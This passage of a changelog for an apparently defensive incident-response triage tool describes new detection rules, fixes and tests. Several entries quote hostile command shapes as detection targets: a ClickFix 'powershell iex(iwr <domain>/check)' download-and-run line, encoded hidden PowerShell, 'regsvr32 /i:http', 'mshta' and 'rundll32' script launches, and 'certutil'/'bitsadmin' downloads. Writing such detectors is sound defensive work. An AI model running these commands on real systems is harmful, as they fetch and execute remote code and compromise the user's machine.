- **A Defender detection of a program that was already running is no longer "usually normal" (Windows).** "Defender detected X and stopped it" is the usual case for a file caught before it ran. A detection whose item is a running process (`process:`, `pid:`, `ProcessStart:`) had already run, and a stealer sends saved passwords in its first seconds; an infostealer from a cracked installer, caught while running, sat in the usually-normal group. It now ends "it stopped a program that was already running" (or "it was already running and its action is not on record") and needs attention. Tests in `tests/Test-ClickFix.ps1` (28).

### Added
- **`-FailOn High` / `--fail-on high`: exit 3 for an active High finding (both editions).** For an RMM or SOAR caller that branches on the exit code. Opt-in: without it 0 / 1 / 2 are unchanged. 3 outranks 2. Any value but High is a usage error (exit 1). `Get-RunExitCode` / `run_exit_code`.
- **`-NormalPriority` / `--normal-priority` (both editions).** Keeps normal CPU (and on Linux disk) priority, for a responder who needs the run as fast as possible.
- **Self check against SHA256SUMS (both editions).** A `SHA256SUMS.txt` (or `SHA256SUMS`) beside the script, the one each release attaches, is checked against the script before collection: `ok`, `MISMATCH` (a counted error, exit 2; the run goes on) or `not done` with the reason, in the `Self check` line of `summary.txt`, in `tatar.log` and in the dry run. Catches a copy edited by hand, truncated in transfer or replaced on a shared stick. `Get-SelfCheckVerdict` / `self_check_verdict`.
- **Free space on the evidence volume (both editions).** Under 1 GB free is named before collection, on the console and as a run limitation, and in the dry run: a run that fills the volume stops writing evidence midway and leaves a folder that looks complete. `Get-FreeSpaceNote` / `free_space_note`. `tests/Test-SelfCheck.ps1` and `tests/test-self-check.sh` hold the four functions to the same cases and run the collector end to end (dry runs, and on Linux a real run with an active High finding for exit 3).
- **Viewer: ids, where to start, repeats grouped (`tools/viewer.html`).** Each card line carries the finding id; **Start with** names the first lead of up to three different shapes as buttons; **group repeats** (on by default) lists one shape three at a time with a button for the rest, by the same rule as `summary.txt`; the list is divided into need attention, usually normal and suppressed; limitation lines of one kind past the third are counted. Policy hashes resealed; `tests/test-viewer.py` gains the cases.
- **Repeated limitation lines are counted (both editions).** WHAT COULD NOT BE CHECKED printed one line per process for "the deleted binary behind PID n was NOT recovered"; lines of one shape past the third are now one count line (`Get-CollapsedLines` / `print_limit_lines`). `summary.json` keeps every line.
- **summary.txt lists a repeated rule three at a time (both editions).** Findings that differ only in a quoted name, a path or a number have one shape (`Get-FindingShape` / `finding_shape`); when a shape has more than three in a list, the summary prints three and names the ids of the rest on one line, at most ten (`... and N more of the same shape: TTR-F-..., ...`). A busy workstation raised 34 to 39 leads, most of them a few rules firing on many files. Presentation only: the header counts, `summary.json` and `findings.json` keep every finding. "Start with" in NEXT STEPS names the first lead of up to three different shapes. `tests/fixtures/finding-shape-cases.tsv` holds both editions to one table (`tests/test-finding-shape.sh`, `tests/Test-FindingShape.ps1`, with `Get-SummaryCollapse` cases).
- **summary.txt says what to do next, per lead (both editions).** A finding that needs attention now has a `next :` line (its `recommendation`, until now only in `findings.json`) and, when a correlation rule linked it, a `linked :` line with the other ids. NEXT STEPS opens with this run's own steps - which leads to open first, how many modules did not see everything (root / Administrator is suggested only when a module was refused access; a missing tool or a crash is not cured by elevation), and `allowlist.suggested.json` when usually-normal findings were raised - before the steps every run shares. "Submit binary_hashes.txt to VirusTotal" now reads "look it up in your IOC feed or a reputation service".
- **Autostart commands are judged by what they run, not only where it lives (Windows).** A Run / RunOnce value, a Startup item or a scheduled task action was raised only when its program sat in a user-writable folder, so `powershell.exe -w hidden -enc ...` from System32 raised nothing - the commonest way an intrusion survives a reboot, and a shape the Linux edition already reads in cron and systemd entries. `Get-AutostartCommandRisk` now raises a High for a command that downloads and runs code (the Run-dialog shapes), inline script through `mshta` / `rundll32` (`javascript:` / `vbscript:`) and `regsvr32 /i:http(s)`, and a Review for an encoded PowerShell command alone (`powershell` or `pwsh`, every abbreviation of `-EncodedCommand`) - the severity a running process with one gets, because some management agents register such tasks. One finding per entry, capped at 10; the folder rule still raises its Review for the rest. `tests/Test-AutostartCommand.ps1`, 26 cases, Windows' own task and Run shapes among the quiet ones.
- **Scheduled tasks under `\Microsoft\` are judged as well (Windows).** They were filtered out before any rule saw them; `\Microsoft\` is a folder name, not a signature, and any process allowed to create a task can create one there. The report still lists the non-Microsoft tasks only and names how many others were judged.
- **`Coverage :` in the summary header (both editions).** How many modules did not see everything, before the first finding; the detail stays in WHAT COULD NOT BE CHECKED.
- **The collection runs at lower priority (both editions).** Windows: the BelowNormal class for the collector and the helpers it starts, put back before it exits (a run typed into a console shares that console's process). Linux: `renice -n 10` and `ionice -c 2 -n 7` - best effort at its lowest level, not idle, which gets no disk time on a busy host. No privilege needed.
- **PowerShell script blocks that download and run code (Windows).** `eventlogs` read the newest 500 event 4104 records only to copy 50 into `evt_4104.csv`, and judged none of them. It now reads 1000 and raises a Review for a short block (up to 2000 characters) that fetches code and runs it, judged like a Win+R command; one finding per host, at most ten. Review, not High: an installer one-liner (scoop, choco) has the same shape; COR-03 links it to a RunMRU command for the same host. When the collector's own script blocks land in a PowerShell log that is already full, the run now says they may have pushed the oldest events out (seen in the lab with script-block logging on: 142 of the collector's own blocks in a full 15 MB log). Tests in `tests/Test-ClickFixCorrelation.ps1` (17); lab stand-in W53 (RunMRU and 4104 for the same host, linked).
- **COR-03 `clickfix-lure-and-detection` (Windows).** A command typed into Win+R that downloads and runs code (RunMRU, High) and a Defender detection or a PowerShell script block that name the same host are linked: confidence 0.85, `relatedIds` both ways, severity unchanged. Linked by host, not path; one machine alone is not enough; a detection recorded for another account is not linked (Defender findings now name the detection user); RunMRU keeps no time per entry, so no time window is forced and the reason says the order is not known. Written after a machine in ordinary use held a ClickFix command in RunMRU and a separate SuspClickFix detection for a different host, which must stay two findings. Tests: `tests/Test-ClickFixCorrelation.ps1` (13).

### Fixed
- **The lowered priority was not put back after Ctrl+C or a crash (Windows).** It was restored only at the exits; a run typed into a console and interrupted during the modules left that console at BelowNormal. The module loop now restores it in a `finally`.
- **A host without `timeout(1)` ran every external command unbounded, in silence (Linux).** `bounded()` falls back to running the command directly; the run now says so once, as a run limitation.
- **Two recommendations did not fit their findings (both editions).** The `users` text told the reader to set a password for a sudoers NOPASSWD rule or an extra Administrators member; it now covers privilege rules as well as accounts. The `firewall` category (Defender real-time protection off, an exclusion on a user-writable folder) had no text and fell to the generic one; it has its own.
- **The Windows summary.txt named no finding id.** Every line read `[High] (category) message`, so a lead in the summary could not be found in `findings.json`, in another finding's `relatedIds` or in the viewer by its id. It now starts with `TTR-F-NNN`, as the Linux edition's always has.
- **paste.txt named a module twice (both editions)** when its limitation already began with the module's name (`kernelmods: kernelmods: /lib/modules ...`).
- **A large IOC feed missed the hashes near its top (Linux).** The SHA-256 of a finding's file was matched with `printf "$IOC_HASHES" | grep -q` under `pipefail`. grep found the hash and exited, printf was still writing the rest of the feed and died of SIGPIPE, and pipefail turned the match into "no match": with a 20,000-hash feed and the file's hash first, 20 of 20 runs missed it. The allowlist hash match, the IOC technique lookup, the coverage classifier and the module-name checks had the same shape (shellcheck SC2337). All nine now read a here-string. `tests/test-ioc-feed.sh` holds the 20,000-hash case.
- **A folder a file walk could not read is now named, not passed over (both editions).** The Windows walk (`Get-FilesFast`) caught the error of a folder it could not open and moved on, and the Linux walks sent `find`'s errors to `/dev/null`; a folder that was never opened (another user's profile on a standard-user run) read as "checked, nothing found". Each bounded walk (script scan, temp executables, user folders, model caches, the Linux SUID walk) now counts such folders, access denied apart from other errors, and the run adds a limitation naming the walk, the count and the first folder. Access is not changed. A folder that vanished during the walk is not counted. Tests: `tests/Test-WalkUnreadable.ps1` (8, with a folder the user is denied) and `tests/test-walk-unreadable.sh` (8).

## [1.17.8] — 2026-12-15

### Documentation
- **`docs/THREATS.md` (EN/MN): what the tool finds, by threat type.** Trojans, user-executed lures (ClickFix), RATs, persistence, defense impairment, brute force, accounts, privilege-escalation exposure, lateral movement and name-resolution tampering are in scope; fileless attacks, credential theft, C2 and botnets, ransomware, cryptominers, rootkits, keyloggers and model supply-chain are partial, each with the reason; scanning, removal, real-time monitoring, memory and disk forensics, traffic capture and fleet work are out of scope, with the tool to use instead. A threat missing from the findings is not evidence that it is absent. Linked from both READMEs. The docs-parity gate checks that every module named there exists and that both languages name the same ones.

### Fixed
- **Every file-system walk is bounded by time (both editions).** An audit of the module timings in 72 runs on real and lab machines found the external commands already bounded (`Invoke-Bounded`, `bounded`) and every event-log read capped by count, but the walks of a file tree were not: the Recycle Bin listing reached 265 seconds (fixed in 1.17.7), and a temp folder on a machine in ordinary use held 20 000 executables. Windows: `Get-FilesFast` takes `-BudgetSeconds`, and the script scan, the temp/AppData executable count, the signature/model walk of Downloads, Desktop and Public and the model-cache walk stop after 30 seconds; `Get-FilesByExtension` now walks through `Get-FilesFast` (hidden and system files still left out). Linux: the SUID/SGID walk of `/` stops after 60 seconds, the temp-folder executable walk and both model-file walks after 30. A walk that stops is a run limitation in `tatar.log`, `summary.txt` and `summary.json`, so a partial count is never read as complete. Tests: `tests/test-walk-budget.sh` (a `timeout` double), two cases in `Test-LogFixes.ps1` (L6). 79 test scripts.

## [1.17.7] — 2026-12-15

### Fixed
Found on one Windows machine in ordinary use that had been the target of ClickFix lures (docs/VALIDATION.md, "A machine with a ClickFix attempt").
- **A command typed into Win+R that downloads and runs code is High (Windows).** `powershell iex(iwr <domain>/check -UseBasicParsing)` sat in RunMRU as an ordinary Review. `Test-RunDialogDownloadRun` now recognises the ClickFix shapes - `iex`/`Invoke-Expression` with a web cmdlet, `mshta` with a URL, a WebDAV `\\host@SSL\` path, `certutil -urlcache` / `bitsadmin /transfer`, encoded PowerShell - and the finding says the account should be treated as compromised until what it fetched is known. Other Run-dialog commands stay Review.
- **A Defender detection on a command line is no longer "usually normal" (Windows).** Defender's `Trojan:Win32/SuspClickFix` on a `conhost --headless cmd` line was removed, and because it was "stopped" it went to the usually-normal group. A `CmdLine:` item means the command was already running, so the message now reads `...; it stopped a command line that had already started` and stays among the findings that need attention, with a pointer to RunMRU.
- **An unresolved Defender action is read from its number, and Defender's own Low is not High (Windows).** The 1117 `Action Name` arrived as `%%809`, was not recognised as an action, and a Low-severity PUA on a national e-signature client became High. `Get-DefenderActionName` falls back to `Action ID` (Clean, Quarantine, Remove, Allow, No action, Block); a Low detection is Review.
- **The Recycle Bin listing is bounded (Windows).** 153 items took 265 seconds through the shell, three quarters of the run. `deleted` now stops after 30 seconds and records how many items it did not reach.
- **An autostart that runs a script from ProgramData is raised (Windows).** Programs there stay quiet (game launchers live there), but a scheduled task running `%ProgramData%\...\*.cmd` - the shape of an unofficial activator - was not raised at all.
- **hosts entries for government, military, bank or e-signature names are called out, and a redirect of one is High (both editions).** A single blocking entry for a national e-signature API read like an ad blocker. `Get-HostsSensitiveName` / `hosts_sensitive` name such entries in the finding; a redirect of one raises it to High.

### Tests
- `tests/Test-ClickFix.ps1` (Run-dialog shapes, Defender actions), `tests/Test-HostsSensitive.ps1` and `tests/test-hosts-sensitive.sh` (one shared fixture), three ProgramData cases in `Test-AutostartTarget.ps1`, the command-line Defender case in `usually-normal-cases.tsv`. 78 test scripts.

## [1.17.6] — 2026-12-14

### Fixed
- **An evidence folder that could not be made private is now reported (both editions).** The folder is locked to SYSTEM, Administrators and the collecting user (Windows) or mode 0700 (Linux). On FAT32 or exFAT, the usual format of a USB stick, there are no permissions to set, and a failed `Set-Acl` was swallowed by an empty `catch` and a failed `chmod` sent to `/dev/null`: the folder stayed readable by every user and nothing said so. Windows now reads the volume's file system and keeps the `Set-Acl` error; Linux checks the folder's real mode after `chmod`. Either case is a console warning and a run limitation in `tatar.log`, `summary.txt` and `summary.json`. Tests: `tests/Test-EvidencePrivacy.ps1`, `tests/test-evidence-private.sh` (a stat double for a vfat mount).

### Documentation
- **`docs/PRIVACY` and `docs/EVIDENCE` (EN/MN)** say to format the evidence drive NTFS or ext4/XFS, and that FAT32/exFAT cannot hold a private folder.

## [1.17.5] — 2026-12-14

### Fixed
- **An evidence folder or IOC feed whose path holds `[` or `]` no longer breaks the run (Windows).** The IOC step read the feed with `Test-Path` / `Get-Content` and walked the output folder with `Get-ChildItem -Path`, all of which treat brackets as a wildcard: with `-OutputPath 'E:\Evidence [IR-1]'` or a feed named like that, the summary failed outright (`Summary failed: ... wildcard character pattern is not valid`, exit 2) and no `summary.json` was written. All three now use `-LiteralPath`, as does the memory-image size check. A CI step runs the collector with both paths bracketed and requires the summary and the feed to go through. The Linux edition was checked the same way and was not affected.
- **CI: a fatal collector exit fails the build on Windows too.** The four PowerShell 7 and 5.1 smoke and allowlist/IOC runs printed `$LASTEXITCODE` and went on; they now accept only 0 and 2, as the 32-bit run already did.
- **CI: a fatal Linux collector exit fails the build.** The two Linux smoke runs ended in `|| true`, so exit 1 (a fatal or usage error) passed as long as an earlier `summary.json` happened to exist. Exit 0 and 2 (finished with module errors, normal without root) are accepted; anything else fails.

### Documentation
- **README "Validation at a glance" names the version of each measurement:** 1.17.4 for the tests and stand-ins, 1.17.0 for Atomic Red Team, 1.17.2 for the clean-host count; real systems now 11 (adds the developer workstation, openSUSE, Artix and Manjaro), with 10 faults found and fixed.
- **The version badge shows the full release (1.17.4, not 1.17)** in all four READMEs; the docs-parity gate now holds it to the full `X.Y.Z` of the collectors.
- **`docs/ARCHITECTURE` (EN/MN) names the finding fields later schema versions added** (`fingerprint`, `contentHash`, `relatedIds[]`, `usuallyNormal` and the evidence fields) and points to the schema for the full list.
- **README validation table:** the 45-of-50 line counts the original 50 stand-ins, apart from W50–W52; the developer workstation is named as Windows. `CONTRIBUTING.md` separates the per-module budget (seconds) from a full run (bounded minutes).
- **`docs/VALIDATION.md` Results table** gains the 1.17.4 Artix and Manjaro runs (it had stopped at 1.9.0) and says that the dated rounds below it are records of the version they name. **README (EN/MN)** says in one sentence what the 1.10 summary shows: attention first, usually normal grouped, timed findings, what could not be checked.
- **Stale figures:** `tests/WINDOWS_TEST_PLAN.md` no longer cites the 1.x test count and module total; `docs/ARCHITECTURE.md` names RFC 3227 like its Mongolian twin.
- **`docs/VALIDATION.md` scope table:** the hosts once marked "(later)" are marked done.
- **`docs/SECURITY-TESTING.md` cites the CI run of the tagged commit** (`46ad1b2`, v1.17.4) instead of the commit before it.

## [1.17.4] — 2026-12-13

### Added
- **A "usually normal" reading group, and `schemaVersion` 1.10 (both editions).** A run on a machine nobody has touched still raises a dozen findings — the shapes listed in [`docs/EXPECTED.md`](docs/EXPECTED.md) — and the two or three worth a look first were being read last. Every finding now carries `usuallyNormal`, `summary.json` carries `attentionCount` and `usuallyNormalCount` (which always add up to `activeFindingsCount`), and `summary.txt`, the console line and `tools/viewer.html` lead with "N need attention, M usually normal". This is a **reading order, not a severity and not a suppression**: the finding keeps its severity, stays in `findings[]` and is listed under its own heading rather than hidden, so a reader who filters on `severity` sees exactly what they saw before. A `High` finding is never usually normal, whatever its message says. Both editions are held to one table by `tests/fixtures/usually-normal-cases.tsv` (`tests/Test-UsuallyNormal.ps1`, `tests/test-usually-normal.sh`); the Linux side matches case-sensitively and the Windows side with `-match`, which is the drift the shared table exists to catch. Deliberately left off the list: `Enabled local account with NO password required` — it is usually a policy flag on an account that does have a password, but it is still a setting someone has to go and fix.
- **Module coverage, and a "What could not be checked" section (both editions).** `moduleStatus` said whether a module *finished*; it did not say whether what it collected was the whole picture, so a module that crashed or could not read what it needed produced exactly the same empty section as one that looked and found nothing. Each entry now carries `coverage` — `Collected`, `Partial`, `AccessDenied`, `NotAvailable`, `Skipped` or `Error` — and `summary.txt` ends with a section naming every module whose coverage is not `Collected`, with the reason verbatim underneath; `tools/viewer.html` leads with the same count. The word is derived from the entries that module already wrote to `moduleLimitations`, so there is one source of truth and nothing new for a collector to remember to set, and anything the derivation does not recognise falls to `Partial`, which still says the coverage is incomplete. Limitations raised before any module started are reported against the run rather than a module. Both editions are held to one table by `tests/fixtures/module-coverage-cases.tsv` (`tests/Test-ModuleCoverage.ps1`, `tests/test-module-coverage.sh`).
- **"When not to use Tatar" in both READMEs.** Six cases where another tool is the right one: evidence for a case that may go to court, a host you already believe is compromised and still running, needing a verdict rather than leads, needing a rootkit to be found, continuous monitoring or a fleet console, and a machine that is not yours to run tools on.
- **TIMED FINDINGS in `summary.txt` (both editions).** Findings that name a UTC time (an event, a file write, a first and last detection) are listed again oldest first, so a sequence - a service installed, an account added, a log cleared - reads as one. Only a time marked `Z` or `UTC` is taken; a bare date is not. `Get-FindingTime` and `timed_findings` are tested on the same cases.
- **CI runs weekly, cancels a superseded run, and stops a hung job** (`schedule`, `concurrency`, `timeout-minutes` on every job). The Windows PowerShell 5.1 job adds a run under 32-bit PowerShell (WOW64) that must raise no COM finding and no error.
- **A release needs a green CI run of the tagged commit.** `release.yml` does not run the tests again; it now looks up the CI workflow for exactly that commit and stops when none succeeded.

### Fixed
- **One timestamp format everywhere: ISO 8601, UTC, second precision (both editions).** Findings rendered file times with a bare `{0:yyyy-MM-dd HH:mm}` on a LOCAL `DateTime` and no zone marker, so a reader took the host's local clock for UTC and was silently wrong by the time-zone difference — and on Linux `timeline.csv` was written with `stat -c '%y'`, local time with an offset, while the Windows edition wrote UTC, so output from the two could not be sorted together. Every timestamp the collectors write now goes through `Get-IsoUtc` / the new `iso_mtime`, and the event time in a finding is the artifact's own time, distinct from `collected_at`. `Get-IsoUtc` also stopped being fatal on a missing timestamp: binding `$null` to its `[datetime]` parameter threw and took the whole `indicators` module down, losing nine findings on a real run, because one projected object had no `LastWriteTimeUtc`. An unknown time is now `-`. `tests/Test-TimeRule.ps1` holds the collector to the single format and fails on any bare date format left in it.
- **One finding per driver package, not per module (Linux).** VirtualBox Guest Additions alone raised two `Kernel module is out-of-tree or unsigned` Reviews on every Rocky and CentOS run, and a product that installs setuid helpers under `/opt` raised one per file. Out-of-tree/unsigned modules, force-loaded modules and SUID binaries outside the standard paths are now each raised as ONE finding naming every module or path it covers, so the allowlist and IOC engines — which only ever see message plus detail — can still match each one.
- **COM hijack: a per-user registration that names the same server as the machine-wide one is no longer a finding (Windows).** Found on machines in ordinary use: Java 8 had written its ~4,400 `{CAFEEFAC-...}` CLSIDs to HKCU as well as HKLM, each naming the same `jp2iexp.dll` under Program Files, and every one was a High: 99% of each report. The rule now compares the two values (environment variables expanded, quotes and arguments removed, case ignored) and raises a High only when HKCU names a different server; the report counts the ones that matched. `tests/Test-ComServerPath.ps1` covers the comparison.
- **The script scan no longer goes blind after a package install (Windows).** `obfscan` read only the 100 newest script files under Downloads, the Desktop and the temp folder. Found on a developer PC: one `npm install` on the Desktop put 3,388 fresh files there, and the eleven scripts the run before had flagged were no longer read at all, with nothing to say so. Package trees (`node_modules`, `vendor`, `bower_components`, `.git`, virtual environments, `site-packages`, `__pycache__`, `.vs`) are no longer entered, the report names them, and when a folder still holds more recent scripts than the scan reads, a limitation says how many were left unread.
- **COM: the machine-wide side is read through both registry views (Windows).** A 32-bit COM server registers under `Software\Classes\Wow6432Node\CLSID`, which the 64-bit view does not show, so every 32-bit CLSID looked absent from HKLM and its per-user copy became a hijack. Both views are now read and a match in either one clears the CLSID; on the development machine 244 CLSIDs exist only in the 32-bit view. The decision itself moved into `Get-ComVerdict`, covered by `tests/Test-ComServerPath.ps1`.
- **COM: an 8.3 short path no longer looks like a different server (Windows).** One hive naming `C:\PROGRA~1\Java\...\jp2iexp.dll` and the other the long form of the same file compared as different strings. The short component is expanded before the comparison; a bare or relative value is deliberately left alone, so the collector's own working directory can never be read into a path that was not in the registry.
- **The script scan's `IEX` pattern now has word boundaries (Windows).** The bare literal is matched case-insensitively and hit inside ordinary words: `SetDisableHeliExplode` in a game's bundled JavaScript raised an obfuscated-script finding. The finding also reads `IEX (Invoke-Expression alias)` instead of the raw regex.
- **The script scan's per-folder cap is spent per subfolder (Windows).** The cap of 100 was per scanned root, so one noisy project tree could still consume the whole budget for Downloads, the Desktop or the temp folder by modification time. It is now spent per immediate subfolder (`Get-ObfScanBucket`), and the report names only the package folders actually skipped instead of reciting the whole skip list. `tests/Test-ObfScan.ps1` covers both.
- **IFEO entries are grouped, and a blocking entry is described as what it is (Windows).** A "Defender remover" writes a dozen or more `Image File Execution Options` keys, each raising its own High that said the value "launches attacker binary" — the opposite of the truth, because a `Debugger` of `/` or `systray.exe` is a stub that stops the program from starting. Entries are now grouped into one finding per kind, a blocking entry is reported as impairing defences (**T1562.001**) rather than as a debugger hijack (T1546.012), and security tooling among the targets (`MpCmdRun.exe`, `MsMpEng.exe`, SmartScreen and friends) is called out. Every image is still listed individually in the ASEP section of the report. `tests/Test-IfeoNumber.ps1` covers the classification.
- **"Service with unusual binary path" is judged on the executable, not the arguments (Windows).** A service `ImagePath` is a command line, and matching the whole of it flagged services whose binary sits in Program Files because an argument named a temp path — SQL Server's `MSSQLLaunchpad$SQLEXPRESS` was an unusual binary path on every run of a developer PC. The check now runs on `Get-ServiceImagePath`'s output, the same parser the `hashes` and `privesc` modules use, and the finding names the executable it judged.
- **Arch and Alpine package managers are asked, and an unknown one is no longer a failure (Linux).** With neither `dpkg` nor `rpm` present, `m_apps` returned 1 and the whole run exited 2 on Artix and Manjaro, reporting a failed collection when the only true statement is that one list was not gathered. `pacman -Q` and `apk info -v` are now used, and a host with none of the four gets a note in `moduleLimitations` instead of an error. `pkg_owns` and `pkg_file_intact` also learned `pacman -Qo` / `pacman -Qkk` and `apk info --who-owns`, so on those distributions package ownership can once again clear a SUID binary or satisfy a `packageOwned` allowlist rule — before this, every packaged file there looked unowned.
- **Virtualization is recognised without systemd (Linux).** `systemd-detect-virt` is absent on a systemd-less distribution and on minimal container images, and the environment line then said `virt=unknown` on an obvious virtual machine. The DMI strings under `/sys/class/dmi/id` are now read as a fallback and mapped to the same vocabulary `systemd-detect-virt` uses. It reports `unknown` and never `none`: those strings can show a machine is virtual, but their absence does not prove it is physical.
- **A broken IOC feed is no longer accepted in silence on a host without python3 (Linux).** `feed_problem` began with `have python3 || return 0`, so with no python3 every feed — an HTML error page, a half-written download, a feed holding no indicators — was reported as "readable, WILL be applied". Shell checks now run instead, catching a top level that is not a JSON object and an IOC feed with no indicators, and the run says plainly that only the shallow checks ran so a malformed JSON body would not have been caught. The indicator count gets its own parser: `json_array_items`' existing fallback counts the neighbouring keys' names as values on a feed written as one line, so `{"hashes":[],"ips":[]}` looked full when it was empty.
- **ML model candidates are read newest first (Linux).** The 200-file budget was spent in path order, so on a host with more candidates than that the budget went to whatever sorted first alphabetically and a model dropped today could sit below the cut on every run — the Windows edition already ordered this scan by modification time. A file whose mtime cannot be read sorts last rather than dropping out of the list. `m_indicators` also declares its `f` loop variable, the only one in the module that was left global.
- **A service account added to a group is named, not shown as a raw SID (Windows).** Event 4732 logs the member by SID, and a service SID had no name to fall back on: SQL Server adding `NT SERVICE\MSSQL$SQLEXPRESS` to Backup Operators read as a bare `S-1-5-80-3880718306-...`. `S-1-5-80` and the built-in `S-1-5-{18,19,20}` are now resolved by the local LSA and the finding says the member is a service account; a domain SID is deliberately never translated, because that lookup would leave the host. `tests/Test-ServicePath.ps1` covers both this and the rule above.
- **A malformed call to `Add-Finding` no longer stops the module (both editions).** An unknown severity or artifact class threw, and the throw ended the whole calling module, so one bad call dropped every check after it with only a generic error. The finding is refused and counted as an error naming the message; the module goes on. On Linux the id is now issued after the checks, so a refused call leaves no gap in the `TTR-F` sequence.
- **Old Defender detections with no action on record are a Review (Windows).** Only the newest 300 Defender events are read and the log rolls over, so for a detection older than 30 days the action event (1117) is often simply gone. Such a detection now reads "its action is not on record" and is a usually-normal Review; a recent one with no action stays High. Defender detections are filed under `indicators` instead of `firewall`, so COR-02 links one to an autorun naming the same file.
- **Paths with brackets are read literally (Windows).** The memory image hash, the collector's own hash and the allowlist file used `-Path`, so `E:\Evidence [IR-1]` was read as a wildcard and failed in silence; they use `-LiteralPath`.
- **`manifest_sha256.txt.sha256` is in the artifact dictionary (Windows),** listed before `manifest_sha256.txt` so the more specific entry wins.
- **The browser summary is written without a code page (Windows).** `Add-Content` writes the ANSI code page on PowerShell 5.1 and broke Cyrillic and other profile names; it goes through `Out-FileNoBom` like every other text file.
- **UserAssist names how many folder GUIDs it could not resolve (Windows),** in the report and as `stats.UserAssistUnresolvedGuids`.
- **An IOC match found in the collected files names the file it was found in (Windows),** and that path is in the finding's `paths`.
- **The Recycle Bin's COM object is released (Windows)** in a `finally`, so a repeated `-Modules deleted` does not accumulate it.
- **A custom hosts line is counted as blocking or redirecting (both editions).** `0.0.0.0`, any `127.x`, `::1` and `::` only stop a name resolving, which is what an ad-blocking hosts file does; a routable address points the name at a machine that can answer (T1565.001). Both are still reported, counted apart. openSUSE's stock IPv6 names (`ipv6-localhost`, `ipv6-allnodes` and the rest, where Debian writes `ip6-`) are no longer custom entries.
- **`tatar-siem.py` builds its fingerprint map once,** not once per finding (quadratic in the number of findings).
- **The script scan's limits are documented.** It does not enter package trees (`node_modules`, `vendor`, `site-packages` and the like), so a malicious package's install script is not read by it; it now includes hidden and system files, which the earlier enumeration did not.

### Documentation
- **README: DFIR ORC and CyLR in the comparison, and where Tatar Triage is behind.** The table now holds the collectors closest to this one; the event-log hunters moved to `docs/COMPARISON.md`, and a sentence under the table names what Tatar Triage lacks (code signing, age, one host at a time, event-log depth). Facts from each project's own page, read December 2026.
- **`docs/OUTPUT.md`: schema stability rules** (both languages): a minor `schemaVersion` only adds optional fields; a breaking change needs a major version and is listed field by field.
- **`docs/COVERAGE.md`: Windows and Linux side by side,** area by area, with the reason wherever one edition has no counterpart.
- **`docs/EXPECTED.md`** adds three ordinary Windows shapes: an old Defender detection whose action is not on record, an installer giving its own `NT SERVICE` account a group, and an ad-blocking hosts file.
- **`docs/TESTED.md`: a PASS / PARTIAL status per system,** and the developer workstation, openSUSE Leap 15.4, Artix and Manjaro rows.
- **`docs/MODULES.md`** describes the COM comparison and the script scan's scope; the Windows test plan no longer lists unsigned-driver flagging as missing (it was added in 1.16).
- **No single country's law is singled out.** The evidence-folder paragraph (README, `docs/ARCHITECTURE.md`, both languages) now refers to the law, contract or policy that governs the work, `docs/PRIVACY.md` names the GDPR and CCPA as examples only, and the standards map in `docs/SECURITY-TESTING.md` replaces the national-law rows with RFC 3227, NIST SP 800-61 Rev. 3 and ISO/IEC 27035.

## [1.17.3] — 2026-12-09

### Added
- `attackVersion` in `summary.json` and `findings.json` on both editions: the MITRE ATT&CK release the technique IDs follow (now 20.1), so a reader can tell which matrix a mapping was made against. Optional in both schemas; older output simply lacks it.

### Documentation
- **What a clean machine shows** (`docs/EXPECTED.md`, English and Mongolian): the Review findings an unattacked Linux or Windows machine usually raises (an image's `NOPASSWD` line, VirtualBox Guest Additions modules and helper, a cloud server's root key, an upgrade waiting for a restart, an extra Administrators member), with how to confirm each and how to quiet it. Linked from the README's first-triage section and documentation table.
- **False positives per rule** in `docs/VALIDATION.md`: on the seven systems where nothing was planted, no High finding and 17 Review, counted rule by rule with their source. The README's validation table gains that row.
- The README says how long a run takes, from the tested systems: 10 seconds to a minute on Linux, 25 seconds to 3.5 minutes on Windows.
- `docs/MITRE_ATTACK.md` names the ATT&CK release and the new `attackVersion` field.
- **README: how it compares, and validation at a glance.** A compact table against KAPE, Velociraptor, UAC and Chainsaw/Hayabusa (what each is, platforms, form, whether it gives findings, privilege, fleets, licence), taken from each project's own pages as of December 2026, with "not stated" where a page is silent; and the measured results in one table: the automated test counts, 45 of 50 planted stand-ins, the Atomic Red Team rounds counted against the tests that left something to find, and the real systems. The tested-systems table moved to `docs/TESTED.md` (English and Mongolian) and the analysis-tools table to a paragraph pointing at `docs/TOOLS.md`.
- `docs/COMPARISON.md` adds Velociraptor, Chainsaw and Hayabusa, a section on what the other tools do better, and the sources with the date they were read.

### Tests
- `check_release_integrity.py` RI-11: the contract and security test counts on both READMEs must be the ones `docs/SECURITY-TESTING.md` records, so the front page cannot keep an old figure after a release. A mutation in `tests/test-release-integrity.py` confirms it fails.

## [1.17.2] — 2026-12-07

### Fixed
- **Password guessing against SSH was not counted on hosts that log only to the journal (Linux).** The per-source count of `Failed password` lines read `auth.log` or `/var/log/secure`; a host without either (Debian 12 and later, Fedora, Arch) only had the last sshd journal lines listed, and `lastb` finds nothing there because wtmpdb systems keep no `btmp`. The journal is now counted the same way, and read for `sshd-session` too, which logs the attempt since OpenSSH 9.8. Found on a Debian 13 test VM; `tests/test-ssh-guess.sh` covers both sources.
- **Dates in the event CSVs followed the host's culture and time zone (Windows).** `evt_*.csv` and `evt_defender_detections.csv` wrote an event time as `11/8/2026 8:55:28 PM` on an English host and `08.11.2026 20:55:28` on a German one, in local time and without a zone, so files from two countries could not be put side by side. Every CSV now writes a date as UTC ISO 8601 (`2026-11-08T12:55:28Z`) and a number with a decimal point, whatever the host's culture, like `findings.json`, `summary.json` and `timeline.csv` already did. `tests/Test-CsvCell.ps1` checks it under a German culture.
- **The Administrators list in the report was empty on a non-English Windows.** The report ran `net localgroup administrators`; on a German or French Windows the group is called Administratoren or Administrateurs, and the command listed nothing. The group is now named from its SID (S-1-5-32-544), a local lookup. The findings about administrators already used the SID and were not affected.

### Documentation
- **`docs/PRIVACY.md` (English and Mongolian): personal data and retention.** What in the output can be personal data and when it is collected, what the tool does not do, how to collect less, where the folder goes and who can read it, how long to keep it, and what the organisation that runs it is accountable for under the EU GDPR, the CCPA and similar law. Held to an exact mirror by `check_readme_parity.py --pairs`, and linked from the README's documentation table and Legal section.
- **README: Tested on.** The systems the collector has been run and checked on, as which user and with what result, and the ones not tested yet, in English and Mongolian.
- **Review and sign-off.** `docs/REPORTING.md` (English and Mongolian) gains a sign-off block for the analyst's report, and `summary.txt` reminds the reader to record the review in the report and not in the evidence folder, where any edit breaks the manifest check.

## [1.17.1] — 2026-12-06

### Fixed
